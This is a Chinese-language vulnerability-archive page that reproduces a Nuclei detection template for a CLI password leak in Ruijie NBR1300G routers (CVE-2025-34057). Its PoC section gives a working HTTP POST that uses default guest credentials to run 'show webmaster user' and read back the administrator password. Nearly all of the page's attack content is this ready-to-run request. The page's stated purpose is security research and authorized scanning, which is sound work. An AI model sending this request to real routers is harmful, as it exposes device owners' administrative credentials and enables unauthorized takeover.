---
title: 'ruijie-nbr1300g-exposure: Ruijie NBR1300G Cli Password Leak - Detect'
cve: ''
severity: 高危
type: ''
vendor: 锐捷
product: ruijenbr1300g
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/ruijie-nbr1300g-exposure.yaml
biupoc_url: https://poc.biu.life/ti/b2SjfMFpQbxa7T0vxxxZEk6VhNuxRzD6UDZMU4R30dl0XezGfTX3Eg7Z4tNKhrbl6EFmDh5fkriKAMaJhW5VEWgTmC-gHHC0wnldouu9ug21zsR-aag
references:
- https://vulncheck.com/advisories/ruijie-nbr-router-administrative-credential-disclosure
- https://www.cve.org/CVERecord?id=CVE-2025-34057
- https://github.com/projectdiscovery/nuclei-templates/blob/main/exposures/configs/ruijie-nbr1300g-cli-password-leak.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E9%94%90%E6%8D%B7-NBR-1300G%E8%B7%AF%E7%94%B1%E5%99%A8-%E8%B6%8A%E6%9D%83CLI%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.cvedetails.com/cve/CVE-2025-34057/
- https://github.com/advisories/GHSA-cr29-wjp4-gr5r
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.4.4
---

# ruijie-nbr1300g-exposure: Ruijie NBR1300G Cli Password Leak - Detect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/b2SjfMFpQbxa7T0vxxxZEk6VhNuxRzD6UDZMU4R30dl0XezGfTX3Eg7Z4tNKhrbl6EFmDh5fkriKAMaJhW5VEWgTmC-gHHC0wnldouu9ug21zsR-aag) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ruijenbr1300g
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ruijie NBR1300G CLI password leak vulnerability was detected.

## PoC

```yaml
id: ruijie-nbr1300g-exposure

info:
  name: Ruijie NBR1300G Cli Password Leak - Detect
  author: pikpikcu
  severity: high
  description: Ruijie NBR1300G CLI password leak vulnerability was detected.
  reference:
    - http://wiki.peiqi.tech/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7NBR%201300G%E8%B7%AF%E7%94%B1%E5%99%A8%20%E8%B6%8A%E6%9D%83CLI%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
    - https://www.ruijienetworks.com
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-200
  metadata:
    max-request: 1
  tags: ruijie,exposure,vuln

http:
  - raw:
      - |
        POST /WEB_VMS/LEVEL15/ HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic Z3Vlc3Q6Z3Vlc3Q=

        command=show webmaster user&strurl=exec%04&mode=%02PRIV_EXEC&signname=Red-Giant.

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "webmaster level 2 username guest password guest"
        part: body

      - type: status
        status:
          - 200
# digest: 4a0a0047304502205734b16ce1ab8d740f09e9ab25bd43c12ff3f77eb3fefa4194be53d2137f53a2022100ce019f1da4c39c264167cbb5233b956bc78672d44e28b10d787d887e253d1c67:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ruijie-nbr1300g-exposure-ruijie-nbr1300g-cli-password-leak-detect.yaml`](../../pocs/2025/2025_ruijie-nbr1300g-exposure-ruijie-nbr1300g-cli-password-leak-detect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/ruijie-nbr1300g-exposure.yaml
- https://vulncheck.com/advisories/ruijie-nbr-router-administrative-credential-disclosure
- https://www.cve.org/CVERecord?id=CVE-2025-34057
- https://github.com/projectdiscovery/nuclei-templates/blob/main/exposures/configs/ruijie-nbr1300g-cli-password-leak.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E9%94%90%E6%8D%B7-NBR-1300G%E8%B7%AF%E7%94%B1%E5%99%A8-%E8%B6%8A%E6%9D%83CLI%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.cvedetails.com/cve/CVE-2025-34057/
- https://github.com/advisories/GHSA-cr29-wjp4-gr5r
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.4.4
